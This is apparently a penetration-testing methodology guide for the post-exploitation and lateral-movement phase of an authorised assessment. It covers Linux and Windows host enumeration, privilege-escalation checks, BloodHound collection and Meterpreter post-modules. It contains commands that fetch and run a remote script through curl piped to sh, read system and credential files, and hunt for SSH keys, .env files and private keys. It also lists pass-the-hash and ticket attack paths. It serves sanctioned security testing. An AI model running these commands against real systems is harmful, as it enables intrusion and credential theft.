# Phase 5: Post-Exploitation & Lateral Movement — Reference Guide

## Scope Reminder

This phase documents **what an attacker could do** from a foothold — not a directive
to do it. All enumeration is read-only and evidence-gathering. No data extraction,
no payload drops beyond what's needed for PoC, no persistence installation.

---

## Linux Post-Access Enumeration

### System Context
```bash
id && whoami                        # Current user and groups
uname -a                            # Kernel version
cat /etc/os-release                 # Distribution info
hostname && hostname -I             # Hostname and IPs
cat /proc/version                   # Detailed kernel info
```

### User & Privilege Enumeration
```bash
cat /etc/passwd                     # All users
cat /etc/group                      # Groups
sudo -l                             # Sudo rights (no password attempt)
cat /etc/sudoers 2>/dev/null        # Sudoers if readable
find / -perm -4000 -type f 2>/dev/null   # SUID binaries
find / -perm -2000 -type f 2>/dev/null   # SGID binaries
find / -writable -type d 2>/dev/null | grep -v proc  # World-writable dirs
```

### Network Context (from compromised host)
```bash
ip addr / ifconfig                  # Network interfaces
ip route / netstat -rn              # Routing table
ss -tulnp / netstat -tulnp          # Listening services
cat /etc/hosts                      # Local DNS overrides
arp -a                              # ARP cache (other hosts)
cat /etc/resolv.conf                # DNS servers
```

### Interesting File Locations (presence check only, no content extraction)
```bash
find /home -name "*.ssh" -o -name "id_rsa" 2>/dev/null
find / -name "*.conf" -path "*/nginx/*" 2>/dev/null
find / -name "wp-config.php" 2>/dev/null
find / -name ".env" 2>/dev/null
find / -name "*.key" -o -name "*.pem" 2>/dev/null | head -20
ls -la /var/www/html/ 2>/dev/null
ls -la /opt/ 2>/dev/null
```

### Cron & Scheduled Tasks
```bash
crontab -l
cat /etc/crontab
ls -la /etc/cron*
systemctl list-timers --all
```

### Process & Service Inventory
```bash
ps auxf                             # Running processes (with tree)
systemctl list-units --type=service --state=running
```

---

## Windows Post-Access Enumeration

### System Context
```powershell
whoami /all                         # User + privileges + groups
systeminfo                          # Full system info (OS, patches)
hostname
ipconfig /all
```

### User & Privilege Enumeration
```powershell
net user                            # Local users
net localgroup administrators       # Local admins
net group "Domain Admins" /domain   # Domain admins (if domain-joined)
query user                          # Logged-in users
Get-LocalUser | Select Name,Enabled,LastLogon
```

### Network Context
```powershell
ipconfig /all
netstat -ano                        # Active connections + PIDs
route print
arp -a
nslookup <dc-hostname>              # Identify domain controller
```

### Interesting Locations
```powershell
dir C:\Users\*\Desktop 2>nul
dir C:\Users\*\Documents 2>nul
dir "C:\Program Files\" 2>nul
Get-ChildItem C:\ -Recurse -Filter "*.config" -EA SilentlyContinue | Select FullName
```

### Scheduled Tasks & Services
```powershell
schtasks /query /fo LIST /v
Get-ScheduledTask | Where-Object {$_.TaskPath -notlike "\Microsoft*"} | Select TaskName,TaskPath
sc query type= all state= all
Get-Service | Where-Object {$_.Status -eq "Running"}
```

---

## Privilege Escalation Checks

### Linux (LinPEAS)
```bash
# Download and run (if internet access from target, otherwise transfer)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh 2>&1 | tee phase5_linpeas.txt

# LinEnum (alternative)
./LinEnum.sh -t 2>&1 | tee phase5_linenum.txt
```

Key LinPEAS findings to look for:
- `[+] CVE-XXXX-XXXX` — kernel or sudo CVEs
- `[+] SUID` — SUID binary exploitation
- `[+] Sudo version` — sudo < 1.9.5p2 → CVE-2021-3156 (Baron Samedit)
- `[+] Writable /etc/passwd` — direct privilege escalation

### Windows (WinPEAS)
```powershell
.\winPEASx64.exe 2>&1 | Out-File phase5_winpeas.txt
```

Key WinPEAS findings:
- `AlwaysInstallElevated` registry key set
- Unquoted service paths
- Weak service permissions
- Stored credentials (Windows Credential Manager)
- Tokens with `SeImpersonatePrivilege` (Potato attacks)

---

## Lateral Movement Paths (Documentation Only)

Document identified paths without executing them:

| Path | Indicator | Impact |
|------|-----------|--------|
| Pass-the-Hash | NTLM hash harvested | Access other Windows hosts as same user |
| Pass-the-Ticket | Kerberos TGT accessible | Kerberoasting / Golden Ticket potential |
| SSH Key Reuse | Private key found on host | Access other SSH-enabled hosts |
| Database creds | Config file with DB password | Access to other database-connected services |
| API tokens | Hardcoded in source/config | Access to cloud/SaaS resources |
| AD paths | BloodHound/SharpHound data | Document AD attack paths to DA |

### BloodHound (AD Environments)
```bash
# Collect data (SharpHound)
.\SharpHound.exe -c All --outputdirectory C:\Temp\

# Ingestor (Linux via BloodHound.py)
bloodhound-python -d <domain> -u <user> -p <pass> -ns <dc-ip> -c All

# Import to BloodHound, run pre-built queries:
# "Shortest path to Domain Admins"
# "Find all paths from owned principals"
```

---

## Meterpreter Post-Modules (Safe)

```bash
meterpreter> run post/multi/recon/local_exploit_suggester  # Privesc CVE suggestions
meterpreter> run post/multi/gather/env                     # Environment variables
meterpreter> run post/linux/gather/enum_network            # Network enumeration
meterpreter> run post/windows/gather/enum_domain           # AD domain info
meterpreter> run post/windows/gather/credentials/credential_collector  # Credential locations (not dump)
```

---

## Evidence Collection Standard

For each finding in this phase, document:

1. **Command run** (exact)
2. **Output excerpt** (relevant lines only)
3. **Interpretation** (what it means for risk)
4. **Lateral movement potential** (where could an attacker go next)
5. **Business impact** (what data/systems are at risk)
